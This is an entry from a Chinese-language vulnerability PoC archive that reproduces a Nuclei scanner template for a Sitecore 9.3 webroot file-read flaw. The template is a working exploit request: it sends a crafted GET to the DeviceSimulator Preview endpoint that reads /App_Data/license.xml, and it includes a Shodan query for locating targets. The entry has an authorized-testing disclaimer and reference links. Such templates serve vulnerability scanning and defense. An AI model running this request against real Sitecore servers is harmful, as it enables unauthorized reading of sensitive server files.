---
title: 'sitecore-lfi: Sitecore 9.3 - Webroot File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Sitecore 9.3
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sitecore-lfi.yaml
biupoc_url: https://poc.biu.life/ti/i9bjmv4fhcL19ySt7_izdC_qaSw_GLeMR54vc6j8L8i-lGf1iSlZEstfUeGMI0sDdg-35RKuTiGxV-cYfWwCdQ
references:
- https://www.assetnote.io/resources/research/bypass-iis-authorisation-with-this-one-weird-trick-three-rces-and-two-auth-bypasses-in-sitecore-9-3/
- https://www.tenable.com/plugins/was/113905
- https://blog.scrt.ch/2024/11/25/arbitrary-web-root-file-read-in-sitecore-before-v10-4-0-rev-010422/
- https://www.vicarius.io/vsociety/posts/exploiting-sitecore-arbitrary-file-read-cve-2023-33651
- https://www.invicti.com/web-application-vulnerabilities/sitecore-arbitrary-file-read-cve-2024-46938
- https://realalphaman.substack.com/p/sitecore-revisit-cve-2024-46938-cracking
- https://blog.assetnote.io/2023/05/10/sitecore-round-two/
---

# sitecore-lfi: Sitecore 9.3 - Webroot File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/i9bjmv4fhcL19ySt7_izdC_qaSw_GLeMR54vc6j8L8i-lGf1iSlZEstfUeGMI0sDdg-35RKuTiGxV-cYfWwCdQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sitecore 9.3
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SiteCore 9.3 is vulnerable to LFI.

## PoC

```yaml
id: sitecore-lfi

info:
  name: Sitecore 9.3 - Webroot File Read
  author: DhiyaneshDK
  severity: high
  description: SiteCore 9.3 is vulnerable to LFI.
  reference:
    - https://blog.assetnote.io/2023/05/10/sitecore-round-two/
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Sitecore"
  tags: sitecore,lfi,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/sitecore/Sitecore.Mvc.DeviceSimulator.Controllers.SimulatorController,Sitecore.Mvc.DeviceSimulator.dll/Preview?previewPath=/App_Data/license.xml"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<signedlicense id="
          - "<Signature"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022050f20330000196f1e3c613dca575a9239f1f7732c0b31858577bd97431c4d5ce022100e7f12acb35d87d3254d35be90476407acd8aa0332b94da74cec15d754a3c4095:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sitecore-lfi-sitecore-9-3-webroot-file-read.yaml`](../../pocs/2025/2025_sitecore-lfi-sitecore-9-3-webroot-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sitecore-lfi.yaml
- https://www.assetnote.io/resources/research/bypass-iis-authorisation-with-this-one-weird-trick-three-rces-and-two-auth-bypasses-in-sitecore-9-3/
- https://www.tenable.com/plugins/was/113905
- https://blog.scrt.ch/2024/11/25/arbitrary-web-root-file-read-in-sitecore-before-v10-4-0-rev-010422/
- https://www.vicarius.io/vsociety/posts/exploiting-sitecore-arbitrary-file-read-cve-2023-33651
- https://www.invicti.com/web-application-vulnerabilities/sitecore-arbitrary-file-read-cve-2024-46938
- https://realalphaman.substack.com/p/sitecore-revisit-cve-2024-46938-cracking
- https://blog.assetnote.io/2023/05/10/sitecore-round-two/
